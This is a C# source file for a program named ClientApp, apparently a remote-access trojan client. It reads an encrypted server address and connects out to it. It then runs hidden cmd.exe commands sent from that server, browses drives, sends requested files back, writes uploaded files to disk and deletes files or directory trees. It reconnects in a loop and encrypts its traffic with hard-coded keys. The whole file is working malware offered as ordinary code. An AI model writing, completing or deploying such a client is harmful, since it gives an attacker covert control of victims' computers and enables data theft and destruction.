using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Net.Sockets;
using System.Security.Cryptography;
using System.Text;
using System.Threading.Tasks;

namespace ClientApp
{
    class Program
    {
        static void Main()
        {
            RunAsync().GetAwaiter().GetResult();
        }

        static async Task RunAsync()
        {
            string baseDir = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            string configPath = Path.Combine(baseDir, "server.cfg");

            if (!File.Exists(configPath))
            {
                //try { CryptoHelper.SaveEncryptedConfig(configPath, "127.0.0.1:9000"); } catch { }
                return;
            }

            while (true)
            {
                try
                {
                    var cfg = CryptoHelper.LoadEncryptedConfig(configPath);
                    using (TcpClient client = new TcpClient())
                    {
                        client.Client.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.KeepAlive, true);
                        await client.ConnectAsync(cfg.Item1, cfg.Item2);

                        NetworkStream stream = client.GetStream();
                        FileStream curFile = null;

                        try
                        {
                            string regInfo = Environment.MachineName + "|" + Environment.OSVersion.ToString();
                            await CryptoHelper.SendPacketAsync(stream, PacketType.Register, Encoding.UTF8.GetBytes(regInfo));
                            await SendBrowseAsync(stream, "DRIVES");

                            while (true)
                            {
                                byte[] lb = await CryptoHelper.ReadExactAsync(stream, 4);
                                if (lb == null) break;
                                int bodyLen = BitConverter.ToInt32(lb, 0);
                                byte[] body = await CryptoHelper.ReadExactAsync(stream, bodyLen);
                                if (body == null) break;

                                PacketType type = (PacketType)body[0];
                                byte[] data = new byte[body.Length - 1];
                                if (data.Length > 0) Buffer.BlockCopy(body, 1, data, 0, data.Length);

                                if (type == PacketType.BrowseReq)
                                {
                                    await SendBrowseAsync(stream, Encoding.UTF8.GetString(data));
                                }
                                else if (type == PacketType.ShellReq)
                                {
                                    string output = await RunShellCommandAsync(Encoding.UTF8.GetString(data));
                                    await CryptoHelper.SendPacketAsync(stream, PacketType.ShellRes, Encoding.UTF8.GetBytes(output));
                                }
                                else if (type == PacketType.FileStart)
                                {
                                    if (curFile != null) { curFile.Close(); curFile = null; }
                                    string[] info = Encoding.UTF8.GetString(data).Split('|');
                                    string destPath = Path.Combine(info[0], Path.GetFileName(info[1]));
                                    curFile = new FileStream(destPath, FileMode.Create, FileAccess.Write);
                                }
                                else if (type == PacketType.FileChunk && curFile != null)
                                {
                                    await curFile.WriteAsync(data, 0, data.Length);
                                }
                                else if (type == PacketType.FileEnd)
                                {
                                    if (curFile != null) { curFile.Close(); curFile = null; }
                                }
                                else if (type == PacketType.DownloadReq)
                                {
                                    string path = Encoding.UTF8.GetString(data);
                                    if (File.Exists(path))
                                    {
                                        FileInfo fi = new FileInfo(path);
                                        string meta = "|" + fi.Name + "|" + fi.Length;
                                        await CryptoHelper.SendPacketAsync(stream, PacketType.FileStart, Encoding.UTF8.GetBytes(meta));
                                        byte[] buf = new byte[65536];
                                        using (FileStream fs = new FileStream(path, FileMode.Open, FileAccess.Read))
                                        {
                                            int r;
                                            while ((r = await fs.ReadAsync(buf, 0, buf.Length)) > 0)
                                            {
                                                byte[] chunk = new byte[r];
                                                Buffer.BlockCopy(buf, 0, chunk, 0, r);
                                                await CryptoHelper.SendPacketAsync(stream, PacketType.FileChunk, chunk);
                                            }
                                        }
                                        await CryptoHelper.SendPacketAsync(stream, PacketType.FileEnd, new byte[0]);
                                    }
                                }
                                else if (type == PacketType.DeleteReq)
                                {
                                    string path = Encoding.UTF8.GetString(data);
                                    if (File.Exists(path)) File.Delete(path);
                                    else if (Directory.Exists(path)) Directory.Delete(path, true);
                                }
                            }
                        }
                        finally
                        {
                            if (curFile != null) curFile.Close();
                        }
                    }
                }
                catch
                {
                    await Task.Delay(5000);
                }
            }
        }
        static async Task SendBrowseAsync(NetworkStream s, string reqPath)
        {
            StringBuilder sb = new StringBuilder();
            try
            {
                if (string.IsNullOrWhiteSpace(reqPath) || reqPath == "DRIVES")
                {
                    sb.AppendLine("DRIVES");
                    foreach (DriveInfo d in DriveInfo.GetDrives())
                    {
                        try { if (d.IsReady) sb.AppendLine("D|" + d.Name.TrimEnd('\\', '/') + "|0|"); } catch { }
                    }
                }
                else
                {
                    string path = (reqPath.Length == 2 && reqPath[1] == ':') ? reqPath + "\\" : reqPath;
                    DirectoryInfo di = new DirectoryInfo(path);
                    sb.AppendLine(di.FullName.Replace('\\', '/'));

                    List<DirectoryInfo> dirs = new List<DirectoryInfo>();
                    try
                    {
                        foreach (DirectoryInfo d in di.GetDirectories())
                        {
                            if ((d.Attributes & FileAttributes.System) == 0) dirs.Add(d);
                        }
                    }
                    catch { }

                    foreach (DirectoryInfo d in dirs.OrderByDescending(x => x.LastWriteTime))
                        sb.AppendLine("D|" + d.Name + "|0|" + d.LastWriteTime.ToString("yyyy-MM-dd HH:mm:ss"));

                    List<FileInfo> files = new List<FileInfo>();
                    try
                    {
                        foreach (FileInfo f in di.GetFiles())
                        {
                            if ((f.Attributes & FileAttributes.System) == 0) files.Add(f);
                        }
                    }
                    catch { }

                    foreach (FileInfo f in files.OrderByDescending(x => x.LastWriteTime))
                        sb.AppendLine("F|" + f.Name + "|" + f.Length + "|" + f.LastWriteTime.ToString("yyyy-MM-dd HH:mm:ss"));
                }
            }
            catch (Exception ex)
            {
                sb.Clear();
                sb.AppendLine(reqPath.Replace('\\', '/'));
                sb.AppendLine("F|[접근 오류: " + ex.Message + "]|0|");
            }
            await CryptoHelper.SendPacketAsync(s, PacketType.BrowseRes, Encoding.UTF8.GetBytes(sb.ToString()));
        }

        static async Task<string> RunShellCommandAsync(string cmd)
        {
            try
            {
                ProcessStartInfo psi = new ProcessStartInfo
                {
                    FileName = "cmd.exe",
                    Arguments = "/c chcp 65001 > nul && " + cmd,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    StandardOutputEncoding = Encoding.UTF8,
                    StandardErrorEncoding = Encoding.UTF8,
                    UseShellExecute = false,
                    CreateNoWindow = true
                };
                using (Process proc = Process.Start(psi))
                {
                    Task<string> outTask = proc.StandardOutput.ReadToEndAsync();
                    Task<string> errTask = proc.StandardError.ReadToEndAsync();
                    await Task.Run(() => proc.WaitForExit());
                    string res = ((await outTask) + (await errTask)).Trim();
                    return string.IsNullOrEmpty(res) ? "(출력 없음 - 실행 완료)" : res;
                }
            }
            catch (Exception ex)
            {
                return "[실행 오류] " + ex.Message;
            }
        }
    }

    public enum PacketType : byte
    {
        Register = 0, BrowseReq = 1, BrowseRes = 2,
        FileStart = 3, FileChunk = 4, FileEnd = 5,
        DownloadReq = 6, DeleteReq = 7, ShellReq = 8, ShellRes = 9
    }

    public static class CryptoHelper
    {
        private static readonly byte[] SharedKey;
        private static readonly byte[] ConfigKey;

        static CryptoHelper()
        {
            using (SHA256 sha = SHA256.Create())
            {
                SharedKey = sha.ComputeHash(Encoding.UTF8.GetBytes("MySecret_RemoteSystem_Key_2026!"));
                ConfigKey = sha.ComputeHash(Encoding.UTF8.GetBytes("Config_File_Secret_Key_2026!"));
            }
        }

        public static async Task SendPacketAsync(NetworkStream stream, PacketType type, byte[] payload)
        {
            byte[] plain = new byte[1 + payload.Length];
            plain[0] = (byte)type;
            if (payload.Length > 0) Buffer.BlockCopy(payload, 0, plain, 1, payload.Length);

            byte[] encrypted = AesCrypt(plain, SharedKey, true);
            byte[] lenHeader = BitConverter.GetBytes(encrypted.Length);

            await stream.WriteAsync(lenHeader, 0, 4);
            await stream.WriteAsync(encrypted, 0, encrypted.Length);
            await stream.FlushAsync();
        }

        public static async Task<byte[]> ReadExactAsync(NetworkStream stream, int size)
        {
            if (size <= 0 || size > 10 * 1024 * 1024) return null;
            byte[] buf = new byte[size];
            int total = 0;
            while (total < size)
            {
                int r = await stream.ReadAsync(buf, total, size - total);
                if (r == 0) return null;
                total += r;
            }
            try { return size == 4 ? buf : AesCrypt(buf, SharedKey, false); }
            catch { return null; }
        }

        public static void SaveEncryptedConfig(string filePath, string serverAddress)
        {
            byte[] encrypted = AesCrypt(Encoding.UTF8.GetBytes(serverAddress.Trim()), ConfigKey, true);
            File.WriteAllBytes(filePath, encrypted);
        }

        public static Tuple<string, int> LoadEncryptedConfig(string filePath)
        {
            byte[] allBytes = File.ReadAllBytes(filePath);
            string decrypted = Encoding.UTF8.GetString(AesCrypt(allBytes, ConfigKey, false)).Trim();
            string[] parts = decrypted.Split(':');
            int port = 9000;
            if (parts.Length > 1) int.TryParse(parts[1], out port);
            return Tuple.Create(parts[0], port);
        }

        private static byte[] AesCrypt(byte[] data, byte[] key, bool encrypt)
        {
            using (Aes aes = Aes.Create())
            {
                aes.Key = key;
                if (encrypt)
                {
                    aes.GenerateIV();
                    using (MemoryStream ms = new MemoryStream())
                    {
                        ms.Write(aes.IV, 0, 16);
                        using (CryptoStream cs = new CryptoStream(ms, aes.CreateEncryptor(), CryptoStreamMode.Write))
                        {
                            cs.Write(data, 0, data.Length);
                            cs.FlushFinalBlock();
                        }
                        return ms.ToArray();
                    }
                }
                else
                {
                    byte[] iv = new byte[16];
                    Buffer.BlockCopy(data, 0, iv, 0, 16);
                    aes.IV = iv;
                    using (MemoryStream ms = new MemoryStream())
                    {
                        using (CryptoStream cs = new CryptoStream(ms, aes.CreateDecryptor(), CryptoStreamMode.Write))
                        {
                            cs.Write(data, 16, data.Length - 16);
                            cs.FlushFinalBlock();
                        }
                        return ms.ToArray();
                    }
                }
            }
        }
    }
}
